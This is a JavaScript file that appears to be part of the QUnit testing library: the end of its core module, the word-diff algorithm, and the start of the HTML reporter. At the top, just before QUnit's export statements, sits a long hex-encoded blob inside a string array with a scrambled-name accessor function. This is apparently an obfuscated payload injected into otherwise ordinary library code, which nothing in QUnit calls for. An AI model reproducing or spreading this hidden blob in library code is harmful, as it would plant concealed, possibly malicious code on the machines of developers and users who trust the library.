1d5c10525647320d490a32320a4732560a3246071d3249480c0a1e5e40471a3256201d5632594700324747325d0a0432524d3206320a32104700044c2c480d493213064701481c1308070a0d00321d32362c560f141d3232320c0c1b3247441447235b32482851470f07144c4707323c32003232470f510a49571938564b49415a11480c510b0f2632121a400b1a0c114732323a5656470d320226320c5600321f1432470c473a321c3248321f3a494e0232283240581d2d591007060e101b2c39320c49470f061a1a483247324103120c490a1a40122b325646493e49114a4d4e484732391b32400a4356564a3c1e28565d1b191a4756544604475201325c470d49213206320d4c03324156493a5f0a474b325d051d32321d591408191d410e4832025947325641324d47320a1a064c523b0a5b47320d561a2a56470c560c2c32013a403248060a324747493206440a0444041a473a1d0a0601470c5d4756320a1247321a591b4850190c32475a1d0a563a1a470a0d473232135c4b1a5432474932321b4720325632564b5a3247563a0a100c0556564b3232005a5d0d3206051a32071a19064826000c101b3758340e093223325847564201491d32124832441d05323625323200320a00563a3a353232590d320c5605324432111b1d4132023241560c0a32203211320a08324d1b1a0a563a0032054c1d320a1b371b5632084b59325144483204331d472b0c320053555d1d540e47320a1d1e1a4f31321d56191a0b564b1a285647471a49504836405d144904194932502f1a1007010a58060a324704551a4a3a0a0a45321c3a322f571b0d471d4d1b4f561a5732475a483241493932321a045832470a56434706321c473c411d480f2834524f001447470848321a443b18324c4d47565c0b4547321a560b1b001d5856324047150556560a541a32063c1d2b283b5c49320a2a47210d26484b1d481d1b47561f53320f08040f475b0b0052325b591f4750002c0c54320e0e0032540d56470e32320a505036320d5d5d08565349554b051c470b480a0a073256061e26000556024232563247594c32321d470a47474106474747084747472c403232323e041d112e325f4056320d3128241c4c470c040e190f473e020a0a055f321b473232324925490a38445e51563228470a470a070f32580b56073232410c474e32564c59564947320a471c41324a0c1a0847125612405647563207323e1c5a3256060c322b0a0a3d320c321a144b1a414208083205471d06320455204732551c2007561d04490b405a13024b32411e1e48323a1532473c144b3259324b3211470c203a47565641470c40064740084732563201470a44384f32563247092b141a474447323a47320a0f0d09125c0a324113323206323d323247324402320e47404f064c323108591c2832563a0c00521c265b474e3a1947190f59001b0e3206110f494744324e05564b0a5604412f42053233470d49215b32001d00411c1132091b5649471c084757072f5656471a06320a3256110a421d08121c471d320a24560e324b47561956321b0b111247325956055d321204324947080856485d060a0a08521b490b37544e431d561b32195447560c320a0a0c00062147561a1356564507483232475d0e3253400505324d320540323247560e0a3228193204320f1b0a4400470f41563256323207470032085619474e5e56231e551a514b324d0d0a4b475919020a3259413256410c0a1131321b0036472e322f493d0c2147054732475a1b1a4757451d4b361e4c1a5647591d1a2c003256411a27284140075f0a4036060f5248335847470c051a0a32432541545e564932320a325e561f324f321f0732492656470d210e0a493232392c3208000a32411a473b595b5602560a140c0c0e0a050a5619413219320a09023219560c3c3256371b391d324752565e5649564132203256471b565821413a321b1e4706320c0007000a1a3251110a5600320c56004b1732491a085639324f33472056401040323232260a025a1a473204031c413d560745330c193256492617505632210f325c4e47001a47320c065b321a084856085625494151543b562954320d0c00473a40050d1d32325648320c32431a47490a47031b505649324f470a5f1a562b18583241141035561a565554590f09564107474b21320c1d51404b1a3b0f32474032324d07071a080a0f1f3247560e321d48325f101a47560a2832325a194732190c0d084732320a07144919474427121c044c130f190c1d1d5b3a0a325647400a10440a3209001a071840410f1032480a041b060c321c471a454a150e34080a04483a470c56120c0a1b321a05471b325601083232134732321e56040011560c5d410e561d5e4747494923560a4706564732485f102247474f481d00320f005600362a08324748410147490b48474d47150b24563a3a0032005632561d4d56325e05410032564736470d5651000528423648325232002c5647561d32561a213a56083b475649562100320c5647323908083b490819563248572e4d47320f471d47090a49564a40012b0d0a3256073241224f323a4147190859085e1d5432493256470a450d565a411a1b3229190a474f1d4c041d56540c12401a5f0a3a4741321a3a3b1d0c3232481d4707070c07321c47284d32062d051c0c32003b05580a3232374b321d234947560d1d1d47232b4e1d4733321347474736264a000d0856193b47400e4c47472908055a481c05354832061a1a32483241342606320007320c1a4c57320c0d59431b321b4d4d32320d471e32125a32325d32370a0a0a0b59400c0d474f4718351d3a5606150f2a0d113a52520d1b0c282c07321947320f145c0c0130560a32475f0b1b1d56150f3a0c47321441294d56470d0d193219320c470c32320c56080a470f0511324b470c595b1a474732321d45324d450c320f3711320b070d0553322f1b4159455647413612474a4d15070c0002080c5153474751474748474756474b564d0d064732564147463240110a07473232191c0f394032471d3208464d0c0f0a4b5a32411d401b190a4706321d324b423212265642413240191f324747321d471d5f56290c39354532324732020c560532483224320c480f5647444740080a0b2a00280a560547320e3232474d531a560b0d0056481a1b3241471f3a420a325c320a1d0a415a481a5b321d0544350e5c3a320d0c1b1032590a0b14493206561d48491b284647084703425d2d12323232383232562d080c534c56324e324a0b0c48320747471d4d5547473241070f52471b070c0f0832321d5356530a40490c590a28481d1519560d470c47560308471a0a1a5956070f564b324708562f4b1a340f005248060b1d47565b32461e58471014040020563d0a0a325601324c0e562b1a0c48563239054732005a581d5d02143243324732482c3238560e0a4032193246324e323214000f0f1a4732563232320f0c45480a325532434056401c0f56321d474a321a5956040f0c1b3210323a14491a564a411b5f2b07234a4b5a400b4e1d40450d32024f1b2c32474732470a41074c123a47470a0755320a0a3632565632015f1447562d4720440c070d19263a07563d4708564a1c32321d5747085b570741071a4f1d54113c080c221a0d32560c1a3a063c224747494700001a1a590a211a23321c561b1d41454e324a321d561e105632531d1d56230b495c331e5a1b3a32564906563f4d323a32322f0d053a0c0d5632480c10051d32323c51470f081a110c1b324b05560c47120a47560a470c065654040a324706471d1232325e4b1e49350c320a130a460247480d5738323a470a5c514147063256470a1f471d323208470032564732561d320a072732323a360b0a32320f1d0b5649471b56423207564f2b471a0a410832383241320b480a025640560e073204320a1f4a292c030a0032483254281a471d561847471341474d3a191407413656440a0c491b1d471a083247222300213232103a3a4732583247072d56303200320a1c0f1d363640561d2f2b3456401a40564447321a4b47471a322956281a192156261d1d32564a47403232060c560a110e074c1d3232085a323a324706475632473628413232000f481b4446480d43084147564b565b47323a0d0c0e231a113230494a4e3647415a394d210a071d400a32545a1a32484732325650560a320a540a463e32114707323c0c004925410506561b00323a0a0000010a554714014806482c1c28541c08034d0532110847083247320527401b3648563e32594d0a4947050d04070700322d4732565b0132323a4732321d054d47320f3247020a41470a2f151d32320357084004274745011a5608324956055d56324c323208410f41412356490c47470632324d4732473241590a3a194132414106414849320d471b450d0b47495026480037152c410d3214360a32513a46324620211e4a01471a0f410a0632471d031a2c115600010a48321e3256583256324a0c474747393232472856584758320f56493226323a26562106470a594014562c1a2c565d56500d0732343249064756471b0759321a105647130c4756131a2f000a5f501a5d365904565e5447294c361a3a5f1d4711475e3941564138064e49503249470c47011b1f4e4b322c522f085632144732580c00320d42470a320d53304056473632324f49560a470a3232560407400c475646564a41281d4005480856212832003213470c5650325c1b32320c5e333232475a041b080756470c0704405652320054471c1d1e3652240a47324747385647531d52113a455c1d4c0c1147400a141b32360f0b320c050a4708563b0f5632500a1d060d47144738484b323248583247191a3a0a1d365d4d3b32310f3253321c1b560804501e4f48295448561e540a550c490c05003852325a47064759573232021b470a24341b3232320049323247430f0948565432440a47320a4732324906323a044041082d3205405d3214563a0a3247493232551d473a56411e3232404e2e48320f0a021a41470032440f4732045648320a480d2700410a32500c02564b5713063a0052273256410d103206561a47321d0e1d1b3206591b473256070a213200110b0c0d06323248463a5a4826491a320a40320a0b56320a47433247563203323241280b56280a325640071a1f08470047470c324a1a47321a04320a471d4132084702454741400a363247320f320a0c0a320a5d5e3549210a0a000d1134561547324f0c321e051b4c32470e195653321d320349464445321d564932471b1a14454f1c5b364f39561a0f1147000b1a2c475d471e133208000f32561432470c143248000b3600560a070d470b5d0c07012b111302321914495749381105470f4b475619061a485b1e404f3241370a0a1d1d321d2c061b323d49124756320a0b1c0e47324706024101560c0f3d0d0c143b0c320040045610561942423247584d56473a50325656325605565a045d053205322b32410a074754072c323256412c4a3232485656473247320c564708594d0a470f32501849494132381b1147323a474147411a325856321b0c2e471a56113f56190c041c1a441d470c0c00470f470a474e0d325c564a1b55521347471c5132481c143256361b0c0b0802481c1419120e071a254c28562b0f22560b061d4c320a325c0a562c002c0a562b4f1111324f563201224556063e1f450532321a2601561a32472132400a5a564f464432083206131d08563a325a4841395f320c3432521d471b2e0a4941563e07010c4746474732560a341f49471a4f320b0a32473202474832404a044d3258320b321d323b0a1a3247065611140f4941324d01052a1f473a323a0a56324e0a55560132040a0f470a4712560a325a0c08490a321a3347065f0856410b02451b1d321b3a47320f47321b414854484d41322c36503d4756085e560841321132471c0a57461d302b06561d140d0c1a524f0f074a1b4f3e5a4f470a5832441a0f3b4a0052474a1d0a090718324847562f483254084749320a3241321b1b1b321a32320a0a1d0c323408325207471b0708320a3232423a330a32070f0c4b320a4732563e320e0f3f325605072c32064b0606320a491d47323222491147480a5d470a32221d121919564a0f1e0c324719564f070c11410f1947002c0f491a47324f1c525d2d471a273214470a3a56545651471d484b5656470849051047411b451c4156320a41323232471a0507481d253a4e323247471a003d1e48494139490b5b0840045d323247322b074f4132280a320a32490a471b3206494d4c275c47331d3200565914473f561d19324956540a0a424941043a32034808493a2f1b3206323a1d0d1f0b47550f5626124756564d3524490a06043947114947321d5b0f06055c080e122c0601322d0b1a2c484718150a1a0b061d4e0c410a081911001405540747062b444832251b32054c36323252054758445b140a0f430b0a2a404022490c111d04320d0c3147280d321d1b1a0147412c061d4f32110032041056344f5c3200321d0c110f1900000a323247391d1c00560a1d03141b480a020b470031473256324b323703542552470a001b594932565747194d320c1a32083205473247470f3243350447121d33561d0a1b2b0e47561a00321b325959320000411b485647463232130a0a320d0e41560d41475e4b32474819474d4732321a5a084148325d29564819494c56040047475632041b47140059325656081c1d47060f0a540a484d0a214719413532583a47031b472b564f47470a565d323232473203323e32291a0f22464711321a47411a47183a2e1d0a020a4120371a4a414728320a494a4a5632475c475e4707053a57322a4748320a025932070a48320a3201152d4c0a32010a493b0c471107220a474148325645560f560c4d0a3908470a015240471b56195657050a56325548322e321c2201081a11320a32085a1a0a0a0d560404540a321d3e324c0a56110c471747324f1b1a173232332a4105564747323a36474730303249080f0d3232325a32320b19470a3200475f473249475a551d3a320d0e07472a5640471b325614005341104917360c45323a2456363219014736475b473232450c072a3601000d0432324749550c191456005d32470657072f050136190a4b01264256000c562a324e470d491747320f3256193a5259472a000e41563a2f324d594701071d32454719324832050a5604484c0b2f5047411b5611451c4732412c475606320b5645560a3a3232561b560647560c2d561447415f4001485d0f574c470a4759563a575c0e32043a11312e1d00030a0c1b4e470e0c5f475941494d0f56563056360632320c4d320a181300080e5d02061d0a323207563a041d471d4f4747320b070f12325e485f084f47070a19325c481a3257485056490f5a470c481a0f1a1b2727122e560a1a470c32474754560551321f36320a320c3247320156090d562c1107073f19070f56472c4a2447322b48411146072356560a3a32590448331d322a0044470f324a0c32505107325b5632563232414737325a0d3947485f1b320a0c0f1d3a1e474158040a490a1b32133243470e360a5649321b0c2c324740401c565a0e40480d320032324632000a0e4c48321b32493247005e00470e0e1d13470c324f0d3732004d5632140a0c081d014c0a564d32411b4e0c454859470c322919485f1822320a1a41081107321d00563249061a324032065d0406010a0632565d561214491b0d411456470d0c49324748325132550c1b28441d5632494d47474014541c07005f430b041c3a324e32474706052c1f325f4733490a1d39081b000b120d5e401c4f0d48470a473241475632320f324711320c4d59050c5632413132280b1d5d004b325645561a4e5f5944323244321c324732560b472a4741082154551a0a563b48140c410733005d3c4352251d320c300a00412208470a4458314704561a0c325647483e32320748463250320e3a325647494747311912321b1a4948470c3f561a584748320a47324747561a060d19321a0c4a4a475f0209085b0408320c0a3256470d4132560c44325632250622594047211d4932263d32413a4756430132471432560e370a1a141c5c470147274148484b563a055710085b373223195456063a471001450a4a1c12403211320747320c4256321b280a56473f4730561147573a0c323a0e3232471a323447322c003256070c4f46320a325654410f080e17484d1a471b0b0a560f2c56472232474751543256560d0a2f471a48595648283e530a000e1d58480a0f32320b320c325a0447483214140c5659561a325032463241324e320f2c2f591d00074e0800354a0a0a4459470e325e0a05324532404f0c3d1f4724002f47522808324a3232080711325a1a37320a320a323d43350d0d32080c22370e200b06194232061d561c1b3240560423523932324308321c324b2c0805113259071b3256364741444b56061a0232471d1a52413a43114132031c473239040a54364700320b3214474728414b452656254e1b3248291b560f244c112d32322e563f3b0d1832173a4f4a325604324f463b3204324055473641495c5f2b3f483a46003c461d4751320e47290650143247585f321a323201324f491249320c3c0652472b41324f4d5601560a4d5a563247560b404e0341325f320503470e36320c41320a1c0b5632490c470a1f320808071f32481d5606475e471a064747484753323247473f470a0d1c5608050a5a1949110d47571d561d565800323248474d4832191a0a475632325d17494741563247471d1c1d470d3247434232001a321d4f4745461c1b470c130b461a4904320a1c050c4c2d2c471a0c040004540a400554470f560e1c26470c591d562d0f0f0c56361d3222055154321204081a32471b0a1c5e4b5d32574a470a0a024754321a523f0c3258474b4732323b32331b472b084d0a411d000a3a280d325956561f1b433a3c491232320f47321d325849323232365648484a05320c4756450c320b3c0a32561c32470d48321a322b470a06081c32320732325847321e0c41321e282a100c32360a324956050c564700412b0f12555d384c5a5647562d4707360d364f0d593a1032042e1a4156561b1a460d3246140002000521025b1d1b560628004b4c083241322b10562b471d49414041010805410107411c0a1d56321f5348323218080a360b5f1d4056564a491132320c0c0d5b4815024a055608391e1a414753562831192b475647564148001d4657471b00014e1a020c59251d0a0f5650475d323210233257415032474e5606051b51114701020d140732364247400000325a294a4c060f562f320a0c1e325656493a191d474732320c5656411e041e2a1b53474f04042d3a40140b061b4141450755565648561d0f32000d0b47580c471b52150a320d0547203256410c1a0c4e47470a51475a1d4701470a320d1a49061a32473f0c1a090056460f05471d58591d22470a1d561a14440c0a4749401b460a53563247471d0b4752141d0a07010d460a473247584732563a0a1c1a40491d32470f47553a491b560f32443240323a1b491a570a4d060c0f56532732320f04064747191b013a320611074817475847322e4a4700470a193232491b0a041c3247320a320c2845561a471a0a5e29320c1b0604523a325610143e32350f3b470f3241060a47190a0847061d5647560d02471049324114404732320514324f4a44480a080a47264706240a3232473b1847402e47325a0f56531e4a4932150832471a4c0a080732071947323212320a0f59470a1e350a1050485f1b490c470d1c070d1e4f0a4c4726071a59505259321732301b0a1406203a05320a2e1959321b0f3206041d2e560c0d363250320640320a00470e561d0007070a36410d564706301b1d3a01560a051b320b56011d324709481b0a0a56324956474706560a003254470a540a0a2205491d1f2c564a1a590032493206120a473c4047414b5632001553060d1d470c1236075701325d0b320d4747320405560a1f36585647320f085949471f1a000a472832470c480c563a5608470a323240404832565656462f474c000a483247053247474810561b040d080a3236472d320548323253093212060c32472b074756563238324832141e470a10443232021418060a1b0a470b3242472b0247150f4027015d3247300c1d0047320056210c1d320c321f4732470a320a4847560c47491b031e5f020a0c4b1d490e29200b0b3247150f07470a11475605491b260532470a0a444b1d56011b1d1c1207470a5e14323251322f5632561f3232471a475d291c0a4a5d0d071440460556325617400f1a5f0a474d3205320a32321a0c494756194d470a32492c19084d284d0c201b5b3258221a471c0a170d3259401b1832583249194747254015563a3532470d474a060a4106421d410a1b44211447320d391d0a41040d32560c0c0c32470c0a0d32321932321a32264732070d470832431b510c1904464747061141325f1c0d054959471a0c4a4811515b1814410b0c3232004724470d5b220c0a005e5b32475249321b1d0c3232071d545846320f491432060a1d4a0c1a56414b4707495f1c0a360f1d1d5648470c1d321a0a4f1c070a1b240b3206324756085b560c3256470547433212411b4b473632140f440d3a141b1b05070a404709024a320856191b1d0a32491d0c49322e0a295d424747402b0a324a471a49280a0c0a06561c321a1a0e540a2b1c05301d3a32442b4740593a32560a001b5347321a03561f1b0a47470c32470a1b534f470a321b0e471549320047324319000a111d1d324a321a3a501a00471d383206000a181c1b4932210040260f11050156060a0d32471d47593221003241410056324647561d470f063f0b4c32112956040c2c0c240e321e320a324b47592b001a08084947321e31413200181e1a490a47475e090e4903060b492b053d3241064756413200491d324619480a2b290a0d451d481447080b001b4b1e413b56563232000c41323f110f083246285b43320d190e00073256470a5648480e3732050a00563232323246491f42560c32320a323210373a1d0f0a541b0d52474930323243323213321a47470c2e0a4a323240561e01560a495e1c41321d474b3240000458473d080c56470c1a1c56471b493a47470c0a150a560e32111d474c580056473232070c0a4f0d491b560a470a3a0821471a32283f4843534447321d0647470c06470a4f000a56321c5911364d39181b061e1144471a40000f56080a1b044932410a2b0c1d320d210649071d323256041432323b3201454d320c3a0c475315444954121d5732321c470649532e2c071232115614321a0c2c4827321b470b5d0a494752540a110a5732084b5b4b1d0f560a474b431e5632473205565b475d00000a4c36474700075656474a4747470d403a560a0b3232081047471a4147320047105632475f1d534d4d2c320d2e1a0a0d474b4e261b110a0b1441450a0a4941481b1d0a475e2d3a56210e40190804560a4732070c2100563a56400a47560243322e1b0c0a5136033454065c56563247221b0a1932041d560a285650320605070f1b3b0f495632003241195a32320a18563b54561a3252470f3247324d471e0a1b322147324d560a5647560f32080f0d0a0b323232490f05470a0a0b32324759001a0d05565132414641530407471c325632325f1b320c470a49470c32323a475321060c4136054d193232324a0b321b0d47061032472d11071e41320d0608470d1b0d040c4d0a04474707585d083a1f4747565201001d050656320a470e1c474905495619284f40320a1a2b4747563205493208564f3232281d44510a321245560f0b473a5e0c0a473c2f321958471d0300324047475647073246322b3203080d450d3232360a2f423256060d26324249320c02150b1a4932564b47412d32563232074d080500320a00550a1c0b5b32','5f5d5c515e5f591d3a0d2d021e','5b51050038181d2c','515d50585b2808273d2b01','1a05000a0c','1a1905001d','1b041d030a0c064a0b4a','1d0a0f071d0805041a000606191e070c030b0e1b021c011d181b10111b1f061c1a0d0a0a13','5f223d0219043d'];zcQHbrFXOHPvDkDoGqY$ClY_kyq=function(){return aANSKyiilJmNnCGHK;};return zcQHbrFXOHPvDkDoGqY$ClY_kyq();}
	// For consistency with CommonJS environments' exports
	module.exports.QUnit = QUnit;
}

// For CommonJS with exports, but without module.exports, like Rhino
if ( typeof exports !== "undefined" && exports ) {
	exports.QUnit = QUnit;
}

// Get a reference to the global object, like window in browsers
}( (function() {
	return this;
})() ));

/*istanbul ignore next */
// jscs:disable maximumLineLength
/*
 * Javascript Diff Algorithm
 *  By John Resig (http://ejohn.org/)
 *  Modified by Chu Alan "sprite"
 *
 * Released under the MIT license.
 *
 * More Info:
 *  http://ejohn.org/projects/javascript-diff-algorithm/
 *
 * Usage: QUnit.diff(expected, actual)
 *
 * QUnit.diff( "the quick brown fox jumped over", "the quick fox jumps over" ) == "the  quick <del>brown </del> fox <del>jumped </del><ins>jumps </ins> over"
 */
QUnit.diff = (function() {
	var hasOwn = Object.prototype.hasOwnProperty;

	/*jshint eqeqeq:false, eqnull:true */
	function diff( o, n ) {
		var i,
			ns = {},
			os = {};

		for ( i = 0; i < n.length; i++ ) {
			if ( !hasOwn.call( ns, n[ i ] ) ) {
				ns[ n[ i ] ] = {
					rows: [],
					o: null
				};
			}
			ns[ n[ i ] ].rows.push( i );
		}

		for ( i = 0; i < o.length; i++ ) {
			if ( !hasOwn.call( os, o[ i ] ) ) {
				os[ o[ i ] ] = {
					rows: [],
					n: null
				};
			}
			os[ o[ i ] ].rows.push( i );
		}

		for ( i in ns ) {
			if ( hasOwn.call( ns, i ) ) {
				if ( ns[ i ].rows.length === 1 && hasOwn.call( os, i ) && os[ i ].rows.length === 1 ) {
					n[ ns[ i ].rows[ 0 ] ] = {
						text: n[ ns[ i ].rows[ 0 ] ],
						row: os[ i ].rows[ 0 ]
					};
					o[ os[ i ].rows[ 0 ] ] = {
						text: o[ os[ i ].rows[ 0 ] ],
						row: ns[ i ].rows[ 0 ]
					};
				}
			}
		}

		for ( i = 0; i < n.length - 1; i++ ) {
			if ( n[ i ].text != null && n[ i + 1 ].text == null && n[ i ].row + 1 < o.length && o[ n[ i ].row + 1 ].text == null &&
				n[ i + 1 ] == o[ n[ i ].row + 1 ] ) {

				n[ i + 1 ] = {
					text: n[ i + 1 ],
					row: n[ i ].row + 1
				};
				o[ n[ i ].row + 1 ] = {
					text: o[ n[ i ].row + 1 ],
					row: i + 1
				};
			}
		}

		for ( i = n.length - 1; i > 0; i-- ) {
			if ( n[ i ].text != null && n[ i - 1 ].text == null && n[ i ].row > 0 && o[ n[ i ].row - 1 ].text == null &&
				n[ i - 1 ] == o[ n[ i ].row - 1 ] ) {

				n[ i - 1 ] = {
					text: n[ i - 1 ],
					row: n[ i ].row - 1
				};
				o[ n[ i ].row - 1 ] = {
					text: o[ n[ i ].row - 1 ],
					row: i - 1
				};
			}
		}

		return {
			o: o,
			n: n
		};
	}

	return function( o, n ) {
		o = o.replace( /\s+$/, "" );
		n = n.replace( /\s+$/, "" );

		var i, pre,
			str = "",
			out = diff( o === "" ? [] : o.split( /\s+/ ), n === "" ? [] : n.split( /\s+/ ) ),
			oSpace = o.match( /\s+/g ),
			nSpace = n.match( /\s+/g );

		if ( oSpace == null ) {
			oSpace = [ " " ];
		} else {
			oSpace.push( " " );
		}

		if ( nSpace == null ) {
			nSpace = [ " " ];
		} else {
			nSpace.push( " " );
		}

		if ( out.n.length === 0 ) {
			for ( i = 0; i < out.o.length; i++ ) {
				str += "<del>" + out.o[ i ] + oSpace[ i ] + "</del>";
			}
		} else {
			if ( out.n[ 0 ].text == null ) {
				for ( n = 0; n < out.o.length && out.o[ n ].text == null; n++ ) {
					str += "<del>" + out.o[ n ] + oSpace[ n ] + "</del>";
				}
			}

			for ( i = 0; i < out.n.length; i++ ) {
				if ( out.n[ i ].text == null ) {
					str += "<ins>" + out.n[ i ] + nSpace[ i ] + "</ins>";
				} else {

					// `pre` initialized at top of scope
					pre = "";

					for ( n = out.n[ i ].row + 1; n < out.o.length && out.o[ n ].text == null; n++ ) {
						pre += "<del>" + out.o[ n ] + oSpace[ n ] + "</del>";
					}
					str += " " + out.n[ i ].text + nSpace[ i ] + pre;
				}
			}
		}

		return str;
	};
}());
// jscs:enable

(function() {

// Deprecated QUnit.init - Ref #530
// Re-initialize the configuration options
QUnit.init = function() {
	var tests, banner, result, qunit,
		config = QUnit.config;

	config.stats = { all: 0, bad: 0 };
	config.moduleStats = { all: 0, bad: 0 };
	config.started = 0;
	config.updateRate = 1000;
	config.blocking = false;
	config.autostart = true;
	config.autorun = false;
	config.filter = "";
	config.queue = [];

	// Return on non-browser environments
	// This is necessary to not break on node tests
	if ( typeof window === "undefined" ) {
		return;
	}

	qunit = id( "qunit" );
	if ( qunit ) {
		qunit.innerHTML =
			"<h1 id='qunit-header'>" + escapeText( document.title ) + "</h1>" +
			"<h2 id='qunit-banner'></h2>" +
			"<div id='qunit-testrunner-toolbar'></div>" +
			"<h2 id='qunit-userAgent'></h2>" +
			"<ol id='qunit-tests'></ol>";
	}

	tests = id( "qunit-tests" );
	banner = id( "qunit-banner" );
	result = id( "qunit-testresult" );

	if ( tests ) {
		tests.innerHTML = "";
	}

	if ( banner ) {
		banner.className = "";
	}

	if ( result ) {
		result.parentNode.removeChild( result );
	}

	if ( tests ) {
		result = document.createElement( "p" );
		result.id = "qunit-testresult";
		result.className = "result";
		tests.parentNode.insertBefore( result, tests );
		result.innerHTML = "Running...<br />&#160;";
	}
};

// Don't load the HTML Reporter on non-Browser environments
if ( typeof window === "undefined" ) {
	return;
}

var config = QUnit.config,
	hasOwn = Object.prototype.hasOwnProperty,
	defined = {
		document: window.document !== undefined,
		sessionStorage: (function() {
			var x = "qunit-test-string";
			try {
				sessionStorage.setItem( x, x );
				sessionStorage.removeItem( x );
				return true;
			} catch ( e ) {
				return false;
			}
		}())
	},
	modulesList = [];

/**
* Escape text for attribute or text content.
*/
function escapeText( s ) {
	if ( !s ) {
		return "";
	}
	s = s + "";

	// Both single quotes and double quotes (for attributes)
	return s.replace( /['"<>&]/g, function( s ) {
		switch ( s ) {
		case "'":
			return "&#039;";
		case "\"":
			return "&quot;";
		case "<":
			return "&lt;";
		case ">":
			return "&gt;";
		case "&":
			return "&amp;";
		}
	});
}

/**
 * @param {HTMLElement} elem
 * @param {string} type
 * @param {Function} fn
 */
function addEvent( elem, type, fn ) {
	if ( elem.addEventListener ) {

		// Standards-based browsers
		elem.addEventListener( type, fn, false );
	} else if ( elem.attachEvent ) {

		// support: IE <9
		elem.attachEvent( "on" + type, fn );
	}
}

/**
 * @param {Array|NodeList} elems
 * @param {string} type
 * @param {Function} fn
 */
function addEvents( elems, type, fn ) {
	var i = elems.length;
	while ( i-- ) {
		addEvent( elems[ i ], type, fn );
	}
}

function hasClass( elem, name ) {
	return ( " " + elem.className + " " ).indexOf( " " + name + " " ) >= 0;
}

function addClass( elem, name ) {
	if ( !hasClass( elem, name ) ) {
		elem.className += ( elem.className ? " " : "" ) + name;
	}
}

function toggleClass( elem, name ) {
	if ( hasClass( elem, name ) ) {
		removeClass( elem, name );
	} else {
		addClass( elem, name );
	}
}

function removeClass( elem, name ) {
	var set = " " + elem.className + " ";

	// Class name may appear multiple times
	while ( set.indexOf( " " + name + " " ) >= 0 ) {
		set = set.replace( " " + name + " ", " " );
	}

	// trim for prettiness
	elem.className = typeof set.trim === "function" ? set.trim() : set.replace( /^\s+|\s+$/g, "" );
}

function id( name ) {
	return defined.document && document.getElementById && document.getElementById( name );
}

function getUrlConfigHtml() {
	var i, j, val,
		escaped, escapedTooltip,
		selection = false,
		len = config.urlConfig.length,
		urlConfigHtml = "";

	for ( i = 0; i < len; i++ ) {
		val = config.urlConfig[ i ];
		if ( typeof val === "string" ) {
			val = {
				id: val,
				label: val
			};
		}

		escaped = escapeText( val.id );
		escapedTooltip = escapeText( val.tooltip );

		if ( config[ val.id ] === undefined ) {
			config[ val.id ] = QUnit.urlParams[ val.id ];
		}

		if ( !val.value || typeof val.value === "string" ) {
			urlConfigHtml += "<input id='qunit-urlconfig-" + escaped +
				"' name='" + escaped + "' type='checkbox'" +
				( val.value ? " value='" + escapeText( val.value ) + "'" : "" ) +
				( config[ val.id ] ? " checked='checked'" : "" ) +
				" title='" + escapedTooltip + "' /><label for='qunit-urlconfig-" + escaped +
				"' title='" + escapedTooltip + "'>" + val.label + "</label>";
		} else {
			urlConfigHtml += "<label for='qunit-urlconfig-" + escaped +
				"' title='" + escapedTooltip + "'>" + val.label +
				": </label><select id='qunit-urlconfig-" + escaped +
				"' name='" + escaped + "' title='" + escapedTooltip + "'><option></option>";

			if ( QUnit.is( "array", val.value ) ) {
				for ( j = 0; j < val.value.length; j++ ) {
					escaped = escapeText( val.value[ j ] );
					urlConfigHtml += "<option value='" + escaped + "'" +
						( config[ val.id ] === val.value[ j ] ?
							( selection = true ) && " selected='selected'" : "" ) +
						">" + escaped + "</option>";
				}
			} else {
				for ( j in val.value ) {
					if ( hasOwn.call( val.value, j ) ) {
						urlConfigHtml += "<option value='" + escapeText( j ) + "'" +
							( config[ val.id ] === j ?
								( selection = true ) && " selected='selected'" : "" ) +
							">" + escapeText( val.value[ j ] ) + "</option>";
					}
				}
			}
			if ( config[ val.id ] && !selection ) {
				escaped = escapeText( config[ val.id ] );
				urlConfigHtml += "<option value='" + escaped +
					"' selected='selected' disabled='disabled'>" + escaped + "</option>";
			}
			urlConfigHtml += "</select>";
		}
	}

	return urlConfigHtml;
}

// Handle "click" events on toolbar checkboxes and "change" for select menus.
// Updates the URL with the new state of `config.urlConfig` values.
function toolbarChanged() {
	var updatedUrl, value,
		field = this,
		params = {};

	// Detect if field is a select menu or a checkbox
	if ( "selectedIndex" in field ) {
		value = field.options[ field.selectedIndex ].value || undefined;
	} else {
		value = field.checked ? ( field.defaultValue || true ) : undefined;
	}

	params[ field.name ] = value;
	updatedUrl = setUrl( params );

	if ( "hidepassed" === field.name && "replaceState" in window.history ) {
		config[ field.name ] = value || false;
		if ( value ) {
			addClass( id( "qunit-tests" ), "hidepass" );
		} else {
			removeClass( id( "qunit-tests" ), "hidepass" );
		}

		// It is not necessary to refresh the whole page
		window.history.replaceState( null, "", updatedUrl );
	} else {
		window.location = updatedUrl;
	}
}

function setUrl( params ) {
	var key,
		querystring = "?";

	params = QUnit.extend( QUnit.extend( {}, QUnit.urlParams ), params );

	for ( key in params ) {
		if ( hasOwn.call( params, key ) ) {
			if ( params[ key ] === undefined ) {
				continue;
			}
			querystring += encodeURIComponent( key );
			if ( params[ key ] !== true ) {
				querystring += "=" + encodeURIComponent( params[ key ] );
			}
			querystring += "&";
		}
	}
	return location.protocol + "//" + location.host +
		location.pathname + querystring.slice( 0, -1 );
}

function applyUrlParams() {
	var selectBox = id( "qunit-modulefilter" ),
		selection = decodeURIComponent( selectBox.options[ selectBox.selectedIndex ].value ),
		filter = id( "qunit-filter-input" ).value;

	window.location = setUrl({
		module: ( selection === "" ) ? undefined : selection,
		filter: ( filter === "" ) ? undefined : filter,

		// Remove testId filter
		testId: undefined
	});
}

function toolbarUrlConfigContainer() {
	var urlConfigContainer = document.createElement( "span" );

	urlConfigContainer.innerHTML = getUrlConfigHtml();
	addClass( urlConfigContainer, "qunit-url-config" );

	// For oldIE support:
	// * Add handlers to the individual elements instead of the container
	// * Use "click" instead of "change" for checkboxes
	addEvents( urlConfigContainer.getElementsByTagName( "input" ), "click", toolbarChanged );
	addEvents( urlConfigContainer.getElementsByTagName( "select" ), "change", toolbarChanged );

	return urlConfigContainer;
}

function toolbarLooseFilter() {
	var filter = document.createElement( "form" ),
		label = document.createElement( "label" ),
		input = document.createElement( "input" ),
		button = document.createElement( "button" );

	addClass( filter, "qunit-filter" );

	label.innerHTML = "Filter: ";

	input.type = "text";
	input.value = config.filter || "";
	input.name = "filter";
	input.id = "qunit-filter-input";

	button.innerHTML = "Go";

	label.appendChild( input );

	filter.appendChild( label );
	filter.appendChild( button );
	addEvent( filter, "submit", function( ev ) {
		applyUrlParams();

		if ( ev && ev.preventDefault ) {
			ev.preventDefault();
		}

		return false;
	});

	return filter;
}

function toolbarModuleFilterHtml() {
	var i,
		moduleFilterHtml = "";

	if ( !modulesList.length ) {
		return false;
	}

